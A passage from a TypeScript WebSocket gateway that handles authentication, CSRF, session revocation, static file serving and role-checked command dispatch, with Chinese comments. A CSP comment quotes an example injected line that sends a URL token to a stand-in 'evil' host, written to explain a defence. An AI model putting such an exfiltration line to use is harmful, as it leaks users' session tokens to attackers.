			const sessionCookie = `${SESSION_COOKIE}=${session.id}; Path=/; Max-Age=${maxAge}; HttpOnly; Secure; SameSite=Strict`;

			res.writeHead(302, {
				location: "/",
				"set-cookie": [sessionCookie, clearPkceCookie],
				"cache-control": "no-store",
			}).end();
		} finally {
			clearTimeout(timer);
			this.#authControllers.delete(ctrl);
			this.#authGate.release();
		}
	}

	async #onUpgrade(req: IncomingMessage, socket: Duplex, head: Buffer): Promise<void> {
		let url: URL;
		try { url = new URL(req.url ?? "/", "http://localhost"); } catch { return reject(socket, 400, "Bad Request"); }
		if (!this.#hostOk(req)) return reject(socket, 421, "Misdirected Request");
		const origin = req.headers.origin;
		if (origin !== undefined && (typeof origin !== "string" || !this.#originOk(origin))) return reject(socket, 403, "Forbidden");
		// S3a：关闭中（drain 或已 close）拒绝一切新升级 —— 不再新建会话或接入
		if (this.#draining || this.#closed) return reject(socket, 503, "Service Unavailable");
		if (this.#conns.size + this.#pending >= this.#limits.maxConnections) return reject(socket, 503, "Service Unavailable");
		this.#pending++;
		let identity: { actor: string; principal?: Principal; expiresAt: number; sid?: string } | undefined;
		try {
			const clientCtrl = new AbortController();
			socket.on("close", () => {
				if (socket.destroyed) clientCtrl.abort();
			});
			const authRes = await this.#authenticateWS(req, url, origin, () => socket.destroy(), clientCtrl.signal);
			if (!authRes.ok) {
				if (authRes.reason === "busy") return reject(socket, 503, "Service Unavailable");
				if (authRes.reason === "timeout") return reject(socket, 504, "Gateway Timeout");
				return reject(socket, 401, "Unauthorized");
			}
			identity = authRes.val;
		} finally {
			this.#pending--;
		}
		if (!identity) return reject(socket, 401, "Unauthorized");
		if (socket.destroyed || this.#closed) return;

		// 异步验签结束后重新校验吊销与过期状态（防止验签在途时发生吊销）
		if (this.#revoked.has(identity.actor) || (identity.principal && this.#revoked.has(identity.principal.id))) {
			return reject(socket, 401, "Unauthorized");
		}
		if (identity.expiresAt <= Date.now()) {
			return reject(socket, 401, "Unauthorized");
		}

		if ([...this.#conns].filter((c) => c.actor === identity.actor).length >= this.#limits.maxConnectionsPerPrincipal) return reject(socket, 429, "Too Many Requests");
		this.#wss.handleUpgrade(req, socket, head, (ws) => this.#onConnection(ws, req, identity!));
	}

	/** W4：WS cookie 握手的显式 CSRF 校验 —— 令牌只能走 Sec-WebSocket-Protocol 头（浏览器侧
	 * new WebSocket(url, [token])，不进 URL 不进日志）；缺失/错误/他会话令牌一律 false。
	 * demo 与 production 的 cookie 路径同一规则；Bearer/query-token 路径不依赖 ambient cookie 不校验 */
	#wsCsrfOk(req: IncomingMessage, sid: string): boolean {
		const protoHeader = req.headers["sec-websocket-protocol"];
		const proto = typeof protoHeader === "string" ? protoHeader : Array.isArray(protoHeader) ? protoHeader[0] : undefined;
		return csrfTokenOk(this.#csrfSecret, sid, proto?.trim());
	}

	async #authenticateWS(
		req: IncomingMessage,
		url: URL,
		origin: string | undefined,
		onTimeout: () => void,
		signal?: AbortSignal,
	): Promise<
		| { ok: true; val: { actor: string; principal?: Principal; expiresAt: number; sid?: string } }
		| { ok: false; reason: "busy" | "timeout" | "unauthorized" }
	> {
		const header = bearer(req.headers.authorization);
		if (this.#cfg.mode === "demo") {
			const token = url.searchParams.get("token") ?? header;
			if (token && timingSafeEqual(createHash("sha256").update(token).digest(), this.#demoToken!)) {
				// demo：actor 由客户端自报，仅用于演示多人协作，不是身份
				const actor = url.searchParams.get("actor") ?? "demo@local";
				if (actor.length > 256) return { ok: false, reason: "unauthorized" };
				return { ok: true, val: { actor, expiresAt: Infinity } };
			}
			// R76-R3：demo 会话 Cookie（/auth/session 以静态网关 token 换得，与生产同形态）——
			// app.js「hash token → 换 Cookie → 带 Cookie 的 WS」流程在 demo 可用；identity 不带
			// principal（与 query 路径同为自报 actor 口径，重连身份一致）。Cookie 无效 → 401。
			const sid = cookieOf(req.headers.cookie, SESSION_COOKIE);
			if (sid) {
				if (!this.#wsCsrfOk(req, sid)) return { ok: false, reason: "unauthorized" };
				const principal = this.#browser.get(sid);
				if (!principal || this.#revoked.has(principal.id) || principal.expiresAt <= Date.now()) {
					return { ok: false, reason: "unauthorized" };
				}
				return { ok: true, val: { actor: principal.id, expiresAt: principal.expiresAt } };
			}
			return { ok: false, reason: "unauthorized" };
		}
		// production：query 里出现凭据或身份一律拒绝，不忽略、不降级
		if (url.searchParams.has("token") || url.searchParams.has("actor")) return { ok: false, reason: "unauthorized" };
		let principal: Principal | undefined;
		let sid: string | undefined;
		if (header) {
			const authRes = await this.#executeAuth(header, onTimeout, signal);
			if (!authRes.ok) return authRes;
			principal = authRes.val;
		} else {
			// cookie 凭证必须带精确命中的 Origin（防跨站 WebSocket 劫持）
			sid = cookieOf(req.headers.cookie, SESSION_COOKIE);
			if (!sid || origin === undefined) return { ok: false, reason: "unauthorized" };
			if (!this.#wsCsrfOk(req, sid)) return { ok: false, reason: "unauthorized" };
			principal = this.#browser.get(sid);
		}
		if (!principal || this.#revoked.has(principal.id)) return { ok: false, reason: "unauthorized" };
		return { ok: true, val: { actor: principal.id, principal, expiresAt: principal.expiresAt, sid } };
	}

	#loadRevocations(): void {
		const isExistingState =
			existsSync(this.#sessionsFile) ||
			existsSync(join(this.#stateRoot, "sessions")) ||
			existsSync(join(this.#stateRoot, ".initialized"));

		if (!existsSync(this.#revocationsFile)) {
			if (isExistingState) {
				const errMsg = "吊销记录文件 revocations.json 缺失，已初始化实例存在吊销状态丢失风险，fail-closed 拒绝启动";
				this.#tryAudit({
					kind: "error",
					sessionId: "-",
					actor: "system",
					summary: errMsg,
					verdict: "deny",
				});
				throw new Error(errMsg);
			}
			// 全新初始化 stateRoot，创建初始 revocations.json（0600）与 .initialized 标记
			this.#saveRevocations();
			try {
				writeFileSync(join(this.#stateRoot, ".initialized"), new Date().toISOString(), { mode: 0o600 });
				chmodSync(join(this.#stateRoot, ".initialized"), 0o600);
			} catch {}
			return;
		}

		try {
			chmodSync(this.#revocationsFile, 0o600);
		} catch {}

		try {
			const raw = readFileSync(this.#revocationsFile, "utf8");
			const parsed = JSON.parse(raw);
			if (!parsed || typeof parsed !== "object" || !Array.isArray(parsed.revoked)) {
				throw new Error("revocations.json 缺少 revoked 数组");
			}
			for (const id of parsed.revoked) {
				if (typeof id !== "string") {
					throw new Error("revocations.json 包含非字符串主体 ID");
				}
				this.#revoked.add(id);
			}
		} catch (err) {
			throw new Error(`吊销存储损坏，fail-closed 拒绝启动: ${err instanceof Error ? err.message : String(err)}`);
		}
	}

	#saveRevocations(): void {
		const tmp = this.#revocationsFile + ".tmp";
		const data = JSON.stringify({ revoked: [...this.#revoked], updatedAt: new Date().toISOString() }, null, 2);
		writeFileSync(tmp, data, { mode: 0o600, encoding: "utf8" });
		try { chmodSync(tmp, 0o600); } catch {}
		renameSync(tmp, this.#revocationsFile);
		try { chmodSync(this.#revocationsFile, 0o600); } catch {}
	}

	#loadSessions(): void {
		if (!existsSync(this.#sessionsFile)) return;
		try {
			chmodSync(this.#sessionsFile, 0o600);
		} catch {}
		try {
			const raw = readFileSync(this.#sessionsFile, "utf8");
			const parsed = JSON.parse(raw);
			if (!Array.isArray(parsed)) throw new Error("browser-sessions.json 必须是数组");
			for (const item of parsed) {
				if (!item || typeof item !== "object") throw new Error("browser-sessions.json 包含非法条目");
				const sid = typeof item.sessionId === "string" ? item.sessionId : (typeof item.id === "string" ? item.id : undefined);
				if (!sid) throw new Error("会话条目缺少有效会话 ID");
				const principal: Principal | undefined = item.principal ?? (item.subject && item.issuer ? {
					id: typeof item.id === "string" && item.id.includes("|") ? item.id : `${item.issuer}|${item.subject}`,
					issuer: item.issuer,
					subject: item.subject,
					groups: Array.isArray(item.groups) ? item.groups : [],
					expiresAt: typeof item.expiresAt === "number" ? item.expiresAt : item.sessionExpiresAt,
				} : undefined);
				if (!principal || typeof principal !== "object" || typeof principal.id !== "string") {
					throw new Error("会话条目缺少有效 principal");
				}
				const sessionExp = typeof item.sessionExpiresAt === "number" ? item.sessionExpiresAt : principal.expiresAt;
				if (typeof sessionExp !== "number" || !Number.isFinite(sessionExp)) {
					throw new Error("会话条目缺少有效过期时间");
				}

				// 崩溃窗口防线：使用真正的 principal.id 比对吊销名单！
				if (this.#revoked.has(principal.id)) {
					continue;
				}

				if (sessionExp > Date.now()) {
					const ok = this.#browser.restore(sid, principal, sessionExp);
					if (!ok) throw new Error("会话条目恢复校验失败");
				}
			}
		} catch (err) {
			throw new Error(`会话存储损坏，fail-closed 拒绝启动: ${err instanceof Error ? err.message : String(err)}`);
		}
	}

	#saveSessions(): void {
		const tmp = this.#sessionsFile + ".tmp";
		const data = JSON.stringify(this.#browser.dump(), null, 2);
		writeFileSync(tmp, data, { mode: 0o600, encoding: "utf8" });
		try { chmodSync(tmp, 0o600); } catch {}
		renameSync(tmp, this.#sessionsFile);
		try { chmodSync(this.#sessionsFile, 0o600); } catch {}
	}

	/** 离职/撤权：废止其浏览器会话、立即断开全部现存连接，并拒绝其后续接入，直到 restorePrincipal */
	revokePrincipal(principalId: string): void {
		// R-Q52-5：先内存撤全部，再各自独立尝试保存/清理；首 err 收集不遮原清理链，
		// 最终固定审计 + 重抛非零可见（不把资源退役装成成功终止）。
		let firstErr: unknown = null;
		if (this.#cfg.gitGrants) {
			try { this.#revokeGitGrantPrincipal(principalId); } catch (err) { firstErr ??= err; }
		}
		try { this.#revoked.add(principalId); } catch (err) { firstErr ??= err; }
		try { this.#saveRevocations(); } catch (err) { firstErr ??= err; }
		try { this.#browser.revokePrincipal(principalId); } catch (err) { firstErr ??= err; }
		try { this.#saveSessions(); } catch (err) { firstErr ??= err; }
		for (const conn of [...this.#conns]) {
			if (conn.actor === principalId) {
				try {
					conn.revoked = true;
					conn.closed = true;
					conn.outbox.clear();
					conn.ws.close(4001, "凭证已吊销");
				} catch (err) { firstErr ??= err; }
			}
		}
		for (const session of this.#sessions.values()) {
			try { void session.expirePending(principalId); } catch (err) { firstErr ??= err; }
		}
		if (firstErr !== null) {
			try { this.#audit.append({ kind: "error", sessionId: "system", actor: principalId, summary: "principal 吊销链部分失败（内存撤销已生效；固定类别）" }); } catch { /* 审计也失败：仍重抛 */ }
			throw firstErr;
		}
	}

	restorePrincipal(principalId: string): void {
		this.#revoked.delete(principalId);
		this.#saveRevocations();
	}

	#serveStatic(req: IncomingMessage, res: ServerResponse, url: URL): void {
		let rel: string;
		try { rel = url.pathname === "/" ? "/index.html" : decodeURIComponent(url.pathname); } catch { res.writeHead(400).end("bad request"); return; }
		const file = resolve(join(this.#webRoot, normalize(rel)));
		let isFile = false;
		try {
			const realRoot = realpathSync(this.#webRoot);
			const realFile = realpathSync(file);
			isFile = (realFile === realRoot || realFile.startsWith(realRoot + sep)) && statSync(realFile).isFile();
		} catch {
			/* 不存在、死链接或符号链接逃出目录 */
		}
		if (!isFile) {
			res.writeHead(404).end("not found");
			return;
		}
		res.writeHead(200, {
			"content-type": MIME[extname(file)] ?? "application/octet-stream",
			// W10：sw.js 与 manifest 加 no-cache（HTTP 缓存不得钉住旧版本，否则 SW 更新与
			// manifest 变更可能长期不可达）；其余静态头不变
			...(basename(file) === "sw.js" || extname(file) === ".webmanifest" ? { "cache-control": "no-cache" } : {}),
			// demo 的 token 在 URL 里（已声明取舍），正因如此更需要 CSP 兜住 XSS。
			// connect-src **不能**写 `ws: wss:` —— 那是 scheme-source，匹配任意主机，
			// 注入的脚本一句 new WebSocket("wss://evil/?t="+location.search) 就把
			// token 送走了。CSP3 规定 'self' 匹配同源的 ws/wss，够用。
			// form-action 是 connect-src 之外的第二条外传路径，且不回落到 default-src。
			"content-security-policy":
				"default-src 'self'; connect-src 'self'; img-src 'self' data:; " +
				"form-action 'none'; base-uri 'none'; frame-ancestors 'none'",
			"x-frame-options": "DENY",
			"x-content-type-options": "nosniff",
			"referrer-policy": "no-referrer",
		});
		if (req.method === "HEAD") { res.end(); return; }
		const stream = createReadStream(file);
		stream.on("error", () => res.destroy());
		res.on("close", () => stream.destroy());
		stream.pipe(res);
	}
}

/**
 * R72-C3：由部署配置的 SCM 仓库 URL 推导 grant.repo（= 代理 RepoMapping 名，合同 A2 全等口径：
 * host[/port] + path，去前导斜杠）。必须已在 gitGrants.repos 登记，否则返回 null —— 签发端
 * fail-closed 不签发（不猜、不回落到策略作用域标签 metadata.repo）。
 */
export function scmGrantRepo(repoUrl: string | undefined, repos: ReadonlyArray<{ name: string }> | undefined): string | null {
	if (!repoUrl || !repos || repos.length === 0) return null;
	let u: URL;
	try {
		u = new URL(repoUrl);
	} catch {
		return null;
	}
	if (u.protocol !== "https:" && u.protocol !== "http:") return null;
	if (u.search || u.hash) return null;
	const path = u.pathname.replace(/^\/+/, "").replace(/\/+$/, "");
	if (!path) return null;
	const host = u.port ? `${u.hostname}:${u.port}` : u.hostname;
	const name = `${host}/${path}`;
	return repos.some((r) => r.name === name) ? name : null;
}

/** 一个会话可以同时连着多个传输（刷新页面、多标签），事件广播给全部 */
const transports = new WeakMap<Session, Set<Conn>>();

const FORBIDDEN_ACTOR_KEYS = new Set(["__proto__", "constructor", "prototype"]);

interface AttachOpts {
	limits: Limits;
	conns: Set<Conn>;
	expiresAt: number;
	sid?: string;
	principal?: Principal;
	revoked: Set<string>;
	isAuthorized: (actor: string, meta: Meta) => boolean;
	isPrincipalId?: (id: string) => boolean;
	/** S3a：网关正在关闭（drain/close）—— 新 prompt/steer 在网关门上被拒，abort/approve 不受限 */
	gatewayDraining?: () => boolean;
	/** S3b：显式 create 是网关级操作（收据幂等），不属于当前会话；由网关判定并定向应答 */
	handleCreate?: (conn: Conn, cmd: Extract<ClientCommand, { type: "create" }>, actor: string) => void;
	/** W16-r3：显式终止是网关级操作（先持久化终止意图，再释放 workspace PVC + durable
	 * 标记终止 + 从会话表摘除）。已过 owner 角色校验，这里做终止与收尾。返回 "ok"=完成
	 * 或幂等（闸命中/实例过期）；"intent-write-failed"=终止意图未落盘（已停执行并清理 Pod，工作区 PVC 保留、不摘表、保持终止闸，连接已
	 * 按 4003 关闭）；"release-failed"=意图已落盘但释放未确认完成（连接保持，可重试，
	 * attach/重复 end 触发后台重试释放） */
	handleSessionEnd?: (session: Session, actor: string) => Promise<"ok" | "intent-write-failed" | "release-failed">;
	/** W16-r3：网关终止判据（内存闸命中或 durable terminating/terminated 在案）。已附着
	 * 连接的消息分派在分派与副作用前逐条检查 —— 除幂等的 session.end 外一律按终止语义
	 * 拒绝（4003），覆盖 create/share/unshare/history/tools/prompt 等全部命令 */
	isTerminated?: (sessionId: string) => boolean;
	/** S5e：游标化轻量重连 —— 客户端最后确认的 lastSeq 与上次 attach 时的 Session 实例
	 * 标识（epoch）。可选；旧客户端不携带则行为不变（始终全量快照） */
	resume?: { lastSeq: number; epoch: string };
}

function attach(ws: WebSocket, session: Session, actor: string, opts: AttachOpts): void {
	const set = transports.get(session) ?? new Set<Conn>();
	const conn: Conn = { ws, actor, principal: opts.principal, outbox: new Outbox(ws, opts.limits), overflow: true, expiresAt: opts.expiresAt, sid: opts.sid };
	set.add(conn);
	opts.conns.add(conn);
	transports.set(session, set);
	session.publish({ type: "session.presence", participants: participants(session) });
	const sendError = (message: string) => conn.outbox.send(JSON.stringify({ event: { type: "error", code: "command_failed", message } }));

	// 连接不能活过凭证：到期关闭（setTimeout 上限约 24.8 天，超长的靠 message 时的再检查兜底）
	const ttl = conn.expiresAt - Date.now();
	const expiry = Number.isFinite(ttl) ? setTimeout(() => ws.close(4001, "凭证已过期"), Math.min(Math.max(ttl, 0), 2 ** 31 - 1)) : undefined;
	expiry?.unref();
	// 半开连接探测：一个周期内没有 pong 就终止
	let alive = true;
	ws.on("pong", () => { alive = true; });
	const heartbeat = setInterval(() => { if (!alive) { ws.terminate(); return; } alive = false; ws.ping(); }, 15_000);
	heartbeat.unref();
	const rate = new RateLimiter(opts.limits.maxCommandsPerSecond);

	ws.on("message", (raw, isBinary) => {
		if (conn.closed || conn.revoked || conn.ws.readyState !== ws.OPEN) return;
		if (opts.revoked.has(conn.actor)) {
			conn.revoked = true;
			conn.closed = true;
			conn.outbox.clear();
			ws.close(4001, "凭证已吊销");
			return;
		}
		if (isBinary) { ws.close(1003, "只接受文本帧"); return; }
		if (!rate.allow()) { ws.close(1008, "命令过于频繁"); return; }
		if (Date.now() >= conn.expiresAt) { ws.close(4001, "凭证已过期"); return; }
		let parsed: unknown;
		try {
			parsed = JSON.parse(String(raw));
		} catch {
			conn.outbox.send(JSON.stringify({ type: "control", control: "error", message: "非法的命令 JSON" }));
			return;
		}
		// 入站必须过运行时校验：类型、长度、枚举、未知字段。校验失败只回给发送者，不广播、不审计为命令
		const checked = parseCommand(parsed, opts.limits.maxPromptBytes);
		if (!checked.ok) { sendError(checked.error); return; }
		const cmd = checked.cmd;
		// 审批人是实际点下按钮的那条连接，不是会话创建者
		try {
			const meta = metas.get(session)!;
			// W16-r3 终止闸：已终止/终止中的会话，旧连接的一切命令在分派与副作用前一律
			// 按终止语义拒绝（4003）—— Session.alive 只挡 Session 命令，挡不住网关直接
			// 处理的 share/unshare/create/history 等；意图写失败后的活实例尤其如此。
			// session.end 例外：交下方分支幂等处理（闸命中 → 无新增动作返回）。
			if (cmd.type !== "session.end" && opts.isTerminated?.(session.sessionId)) {
				set.delete(conn);
				opts.conns.delete(conn);
				conn.closed = true;
				conn.outbox.clear();
				ws.close(4003, "会话已终止（终止中/已终止），拒绝命令（固定类别）");
				return;
			}
			if (!opts.isAuthorized(actor, meta.data)) {
				sendError("资源权限已撤销");
				set.delete(conn);
				opts.conns.delete(conn);
				conn.closed = true;
				conn.outbox.clear();
				conn.ws.close(4003, "资源权限已撤销");
				void session.expirePending(actor);
				session.publish({ type: "session.presence", participants: participants(session) });
				return;
			}
			if (cmd.type === "create") {
				// S3b：显式创建是网关级操作（收据幂等），不写当前会话的命令审计；viewer/approver 无创建权
				const role = roleOf(meta.data, actor);
				if (!role || role === "viewer" || role === "approver") { sendError("无权创建会话：只有 owner 与 editor 可创建"); return; }
				opts.handleCreate?.(conn, cmd, actor);
				return;
			}
			if (cmd.type === "history.page" || cmd.type === "tools.page") {
				// S5a/S5c：只读历史/工具分页 —— 与 attach 同一资源门（上方 isAuthorized 已过），任何成员
				// 角色（含 viewer）可读；不写命令审计（高频读操作不刷审计链）。连接与会话一一对应：
				// 命令里的 sessionId 必须就是本会话，跨会话固定拒绝（不泄漏其他会话的存在性）
				if (!roleOf(meta.data, actor)) { sendError("无权读取该会话（固定类别）"); return; }
				if (cmd.sessionId !== session.sessionId) { sendError(`${cmd.type} 会话不匹配（固定类别）`); return; }
				session.handle(cmd, actor, conn);
				return;
			}
			session.auditCommand(actor, cmd.type);
			const role = roleOf(meta.data, actor);
			if (!role || role === "viewer") { sendError("无权执行命令"); return; }
			if (cmd.type === "share" || cmd.type === "unshare") {
				if (role !== "owner" || cmd.actor === meta.data.owner || cmd.actor === actor || FORBIDDEN_ACTOR_KEYS.has(cmd.actor) || (opts.isPrincipalId && !opts.isPrincipalId(cmd.actor))) {
					sendError("非法共享命令或无权共享"); return;
				}
				const members = { ...meta.data.members };
				if (cmd.type === "share") members[cmd.actor] = cmd.role;
				else delete members[cmd.actor];
				const aclVersion = (meta.data.aclVersion ?? 1) + 1;
				meta.data.aclVersion = aclVersion;
				writeFileSync(meta.file + ".tmp", JSON.stringify({ ...meta.data, members, aclVersion })); renameSync(meta.file + ".tmp", meta.file);
				meta.data.members = members;
				session.setAclVersion(aclVersion);
				void session.expirePending();
				for (const client of set) if (!roleOf(meta.data, client.actor)) {
					set.delete(client);
					client.closed = true;
					client.outbox.clear();
					client.ws.close(4003, "共享已撤销");
				}
				session.publish({ type: "session.presence", participants: participants(session) });
				return;
			}
			if (cmd.type === "session.end") {
				// W16-r1：显式终止是 owner 专属的破坏性操作（释放工作区 PVC，不可逆）——
				// editor 也不行（发起任务/中止 ≠ 终止会话）。终止是收尾操作（同 abort/approve），
				// 不受 drain 门限制。审计已由上方 session.auditCommand 留痕。
				// W16-r3：终止未完成时两类失败如实区分 —— 意图写失败（已停执行并清理 Pod，工作区 PVC 保留、不摘表、保持终止闸）：连接已由
				// 收尾按 4003 关闭（原因串说明），错误无处可投；释放失败（意图已在案、可能
				// 部分删除）：连接保持，向发起者回错误，可重试或交运维处理（attach/重复 end
				// 会触发后台重试释放）。幂等/接管场景返回 "ok"，静默。
				if (role !== "owner") { sendError("无权终止会话：只有 owner 可显式终止"); return; }
				opts.handleSessionEnd?.(session, actor).then((result) => {
					if (result === "release-failed") sendError("会话终止未完成：释放未确认完成（Pod/PVC 可能已部分删除，终止意图已在案，attach 会续释放）；可重试或交运维处理");
				}, () => sendError("会话终止失败（固定类别）"));				return;
			}
			if (cmd.type === "prompt" || cmd.type === "steer" || cmd.type === "abort") {
				if (role !== "owner" && role !== "editor") {
					sendError("无权执行命令：只有 owner 与 editor 可发起任务或中止");
					return;
				}
			}
			// S3a：有序关闭中拒新任务（固定类别）；abort/approve 不受限（手动收尾与在途审批）
			if ((cmd.type === "prompt" || cmd.type === "steer") && opts.gatewayDraining?.()) {
				sendError("网关正在关闭，拒绝新任务");
				return;
			}
			if (cmd.type === "approve") {
				if (role !== "approver") {
					sendError("无权审批：只有 approver 角色可审批");
					return;
				}
			}
			session.handle(cmd, actor, conn);
		} catch { sendError("命令提交失败"); }
	});
	const cleanup = () => { clearTimeout(expiry); clearInterval(heartbeat); opts.conns.delete(conn); };
	ws.on("close", () => { cleanup(); set.delete(conn); session.publish({ type: "session.presence", participants: participants(session) }); });
	// 传输层错误不应连带打死会话：任务在服务端继续跑，用户重连即可续上
	ws.on("error", () => { cleanup(); set.delete(conn); });

	// 控制帧不参与 seq 序列。之前这里发的是一条 seq=lastSeq 的伪 session.state，
	// 它会把前端的 state.seq 直接顶到最新，导致随后 resume 补发的事件
	// 全部被「seq <= state.seq」的去重逻辑丢掉 —— 断线期间的事件实际补不回来。
	// S5e：附带 epoch（Session 实例标识），重连客户端回传后服务端用于识别 Hub 重建。
	conn.outbox.send(JSON.stringify({ type: "control", control: "attached", lastSeq: session.lastSeq, epoch: session.epoch }));
	void session.start().then(() => {
		// S5e：游标化轻量重连 —— epoch 一致（无 Hub 重建）、内存窗口仍覆盖 lastSeq 且补发
		// 区间未跨 ACL 世代 → 只补缺失增量；否则回退下方原全量快照路径。旧客户端
		// （不携 lastSeq/epoch）与一切回退场景行为不变。
		if (opts.resume?.epoch === session.epoch) {
			const resume = session.resumeEvents(opts.resume.lastSeq);
			if (resume.ok) {
				// S5e-r1：补发前先算总字节 —— maxQueuedBytes 可配置且可小于补发窗口上限（1MiB），
				// 逐帧塞入超限会触发 Outbox 1013 断连，客户端带同一游标重连 → 反复断连。超过
				// 限额一半即放弃增量，落回下方全量快照（有界 tail，既有回退路径）
				const meta = metas.get(session)!.data;
				const payloads = resume.events.map(({ seq, event }) => JSON.stringify({ seq, event: personalizeFor(session, meta, event, conn.actor) }));
				const totalBytes = payloads.reduce((sum, payload) => sum + Buffer.byteLength(payload), 0);
				if (totalBytes <= opts.limits.maxQueuedBytes / 2) {
					conn.overflow = false;
					if (conn.closed || conn.revoked || conn.ws.readyState !== conn.ws.OPEN || opts.revoked.has(conn.actor)) return;
					if (!opts.isAuthorized(conn.actor, metas.get(session)!.data)) {
						conn.closed = true;
						conn.outbox.clear();
						conn.ws.close(4003, "资源权限已撤销");
						void session.expirePending(conn.actor);
						return;
					}
					// 补发与快照栅栏同缝：resumeEvents 同步取窗口、这里同步逐帧下发（无 await，
					// #emit 不可能插入），不重不漏；presence/snapshot 按当前 meta 逐连接个性化
					for (const payload of payloads) conn.outbox.send(payload);
					return;
				}
			}
		}
		return session.snapshotFrame((frame) => {
			conn.overflow = false;
			if (conn.closed || conn.revoked || conn.ws.readyState !== conn.ws.OPEN || opts.revoked.has(conn.actor)) return;
			if (!opts.isAuthorized(conn.actor, metas.get(session)!.data)) {
				conn.closed = true;
				conn.outbox.clear();
				conn.ws.close(4003, "资源权限已撤销");
				void session.expirePending(conn.actor);
				return;
			}
			if (frame.event.type === "session.snapshot") frame.event = personalizeFor(session, metas.get(session)!.data, frame.event, conn.actor);
			conn.outbox.send(JSON.stringify(frame));
		});
	}).catch(() => { conn.overflow = false; });
}

function broadcast(
	session: Session,
	event: ClientEvent,
	seq: number,
	target?: unknown,
	isAuthorized?: (actor: string, principal: Principal | undefined, meta: Meta) => boolean,
): void {
	const meta = metas.get(session)!.data;
	for (const conn of transports.get(session) ?? []) {
		if (target && conn !== target) continue;
		if (conn.closed || conn.revoked || conn.ws.readyState !== conn.ws.OPEN || conn.outbox.dead) continue;
		if (isAuthorized && !isAuthorized(conn.actor, conn.principal, meta)) {
			conn.closed = true;
			conn.outbox.clear();
			conn.ws.close(4003, "资源权限已撤销");
			void session.expirePending(conn.actor);
			continue;
		}
		const personalized = personalizeFor(session, meta, event, conn.actor);
		if (conn.overflow) {
			// S5e-r1：overflow 期间被 skip 的广播帧不得被游标越过 —— 转发的 error/session.ready
			// 不带 seq（无 seq 帧客户端不推进 lastSeq），否则游标跳过被丢帧，重连补发永远盖不住缺口。
			// 代价：重连补发覆盖该 error（追加语义）时会重复显示一条，纯客户端展示可接受。
			// 被 skip 的帧不做 { seq, event } 全量序列化（round-2 P2-1：洪泛路径上白付一次），
			// payload 只在下方非 overflow 分支构造
			if ((event.type === "error" || event.type === "session.ready") && conn.outbox.length < 100) conn.outbox.send(JSON.stringify({ event: personalized }));
			continue;
		}
		if (conn.outbox.length >= 100) {
			conn.outbox.clear();
			conn.overflow = true;
			void session.snapshotFrame((frame) => {
				conn.overflow = false;
				if (conn.closed || conn.revoked || conn.ws.readyState !== conn.ws.OPEN) return;
				if (isAuthorized && !isAuthorized(conn.actor, conn.principal, meta)) {
					conn.closed = true;
					conn.outbox.clear();
					conn.ws.close(4003, "资源权限已撤销");
					void session.expirePending(conn.actor);
					return;
				}
				if (frame.event.type === "session.snapshot") frame.event = personalizeFor(session, meta, frame.event, conn.actor);
				conn.outbox.send(JSON.stringify(frame));
			}).catch(() => conn.ws.close());
		} else conn.outbox.send(JSON.stringify({ seq, event: personalized }));
	}
}

interface Meta { id: string; owner: string; repo: string; team: string; createdAt: string; members: Record<string, Role>; aclVersion?: number }
function roleOf(meta: Meta, actor: string): Role | undefined { return Object.hasOwn(meta.members, actor) ? meta.members[actor] : undefined; }
const metas = new WeakMap<Session, { file: string; data: Meta }>();
function participants(session: Session) {
	const counts = new Map<string, number>();
	for (const conn of transports.get(session) ?? []) counts.set(conn.actor, (counts.get(conn.actor) ?? 0) + 1);
	return [...counts].map(([actor, clients]) => ({ actor, clients, role: roleOf(metas.get(session)!.data, actor)! }));
}

/** S5e：快照/presence 的逐连接个性化（resume 补发、attach 快照与 broadcast 同一把尺）；
 * 其余增量事件原样透传 */
function personalizeFor(session: Session, meta: Meta, event: ClientEvent, actor: string): ClientEvent {
	if (event.type === "session.snapshot") return { ...event, view: { ...event.view, role: roleOf(meta, actor)!, participants: participants(session) } };
	if (event.type === "session.presence") return { ...event, role: roleOf(meta, actor) };
	return event;
}

/** 握手后的拒绝：控制帧也受限，所有发送走统一 Outbox 限额 */
function closeWith(ws: WebSocket, message: string, limits?: Limits): void {
	const outbox = new Outbox(ws, limits ?? DEFAULT_LIMITS);
	outbox.send(JSON.stringify({ type: "control", control: "error", message }));
	ws.close(4003, message);
}

function bearer(header: string | undefined): string | null {
	return header?.startsWith("Bearer ") ? header.slice(7) : null;
}

function cookieOf(header: string | undefined, name: string): string | undefined {
	for (const part of (header ?? "").split(";")) {
		const i = part.indexOf("=");
		if (i > 0 && part.slice(0, i).trim() === name) return part.slice(i + 1).trim() || undefined;
	}
}

/** 握手阶段拒绝：升级前还没有 WebSocket，只能直接写 HTTP 响应 */
function reject(socket: Duplex, status: number, text: string): void {
	if (socket.destroyed) return;
	socket.end(`HTTP/1.1 ${status} ${text}\r\nConnection: close\r\nContent-Length: 0\r\n\r\n`);
}

async function withTimeout<T>(
	promise: Promise<T>,
	timeoutMs: number,
	onTimeout?: () => void,
): Promise<{ ok: true; val: T } | { ok: false; timedOut: boolean; err?: unknown }> {
	let timer: NodeJS.Timeout;
	let settled = false;
	const timeoutPromise = new Promise<{ ok: false; timedOut: true }>((resolve) => {
		timer = setTimeout(() => {
			if (!settled) {
				settled = true;
				onTimeout?.();
				resolve({ ok: false, timedOut: true });
			}
		}, timeoutMs);
		timer.unref();
	});
	try {
		const res = await Promise.race([
			promise.then(
				(val) => { settled = true; return { ok: true as const, val }; },
				(err) => { settled = true; return { ok: false as const, timedOut: false as const, err }; },
			),
			timeoutPromise,
		]);
		return res;
	} finally {
		clearTimeout(timer!);
	}
}

// 直接运行时按环境变量启动
if (process.argv[1] && import.meta.filename === process.argv[1]) {
	const root = join(import.meta.dirname, "..", "..");
	const mode = process.env.PERIMETER_MODE;
	if (mode !== "demo" && mode !== "production") throw new Error("必须显式设置 PERIMETER_MODE=demo|production（生产不存在默认模式）");
	const list = (name: string) => (process.env[name] ?? "").split(",").map((s) => s.trim()).filter(Boolean);
	const need = (name: string) => process.env[name] || (() => { throw new Error(`production 缺少 ${name}`); })();
	// S4c：模型 scoped 凭证签发密钥（与模型网关 scopedTokenKey 同一密钥）。编码二选一：
	// 纯 hex（偶数长度，32 字节 = 64 个 hex 字符）或 base64url；先按 hex 试，非纯 hex 按
	// base64url 解（两字母表歧义仅存在于「偶数长度纯 hex」形态，按 hex 解释，口径固定于此）。
	const scopedKeyEnv = process.env.PERIMETER_MODEL_SCOPED_KEY;
	let modelScopedKey: Buffer | undefined;
	if (scopedKeyEnv) {
		const raw = scopedKeyEnv.trim();
